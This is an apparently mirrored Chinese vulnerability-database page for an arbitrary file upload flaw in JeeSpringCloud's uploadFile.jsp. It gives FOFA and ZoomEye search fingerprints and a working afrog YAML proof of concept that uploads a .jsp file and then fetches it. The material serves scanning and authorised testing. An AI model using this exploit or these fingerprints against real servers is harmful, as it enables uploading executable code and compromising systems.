---
title: 'jeespringcloud-uploadfile-fileupload: JeeSpringCloud uploadFile.jsp 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: JeeSpringCloud uploadFile.jsp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeespringcloud-uploadfile-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/1GEQE6qsTWavPZhUnYlyniG0mS6l3xziJisrIFHjptajf16kaILjlPHDrQOh_WXRLBTdEuXpkjnVI3egi91j1UBx-Zys7Lz1H0PcVZGGY1piDBUa6AO-W93jAZoEKE4
references:
- https://cn-sec.com/archives/2181284.html
- https://cn-sec.com/archives/2207385.html
- https://ask.csdn.net/questions/8080860
- https://github.com/13exp/SpringBoot-Scan-GUI/releases
- https://www.ddpoc.com/poc/DVB-2023-5270.html
- https://github.com/SleepingBag945/dddd/releases
- https://update.nsfocus.com/update/listNewNfbDetail/v/ips7.0
- https://stack.chaitin.com/poc/detail/3812
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# jeespringcloud-uploadfile-fileupload: JeeSpringCloud uploadFile.jsp 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1GEQE6qsTWavPZhUnYlyniG0mS6l3xziJisrIFHjptajf16kaILjlPHDrQOh_WXRLBTdEuXpkjnVI3egi91j1UBx-Zys7Lz1H0PcVZGGY1piDBUa6AO-W93jAZoEKE4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JeeSpringCloud uploadFile.jsp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JeeSpringCloud 是一款免费开源的 Java 互联网云快速开发平台，JeeSpringCloud 访问 /static/uploadify/uploadFile.jsp 可上传任意文件。fofa: header="com.jeespring.session.id"zoomeye: header:"com.jeespring.session.id"

## PoC

```yaml
id: jeespringcloud-uploadfile-fileupload

info:
  name: JeeSpringCloud uploadFile.jsp 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    JeeSpringCloud 是一款免费开源的 Java 互联网云快速开发平台，JeeSpringCloud 访问 /static/uploadify/uploadFile.jsp 可上传任意文件。
    fofa: header="com.jeespring.session.id"
    zoomeye: header:"com.jeespring.session.id"
  tags: jeespringcloud,fileuplaod
  created: 2023/11/06

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(56)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /static/uploadify/uploadFile.jsp?uploadPath=/static/uploadify/
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"fileshare\"; filename=\"{{randstr}}.jsp\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{randbody}}\r\n\
        \r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'.jsp')
    output:
      search: '"(?P<bodystr>.+?).jsp".bsubmatch(response.body)'
      bodystr: search["bodystr"]
  r1:
    request:
      method: GET
      path: /static/uploadify/{{bodystr}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_jeespringcloud-uploadfile-fileupload-jeespringcloud-uploadfile-jsp-任意文件上传.yaml`](../../pocs/2025/2025_jeespringcloud-uploadfile-fileupload-jeespringcloud-uploadfile-jsp-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeespringcloud-uploadfile-fileupload.yaml
- https://cn-sec.com/archives/2181284.html
- https://cn-sec.com/archives/2207385.html
- https://ask.csdn.net/questions/8080860
- https://github.com/13exp/SpringBoot-Scan-GUI/releases
- https://www.ddpoc.com/poc/DVB-2023-5270.html
- https://github.com/SleepingBag945/dddd/releases
- https://update.nsfocus.com/update/listNewNfbDetail/v/ips7.0
- https://stack.chaitin.com/poc/detail/3812
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
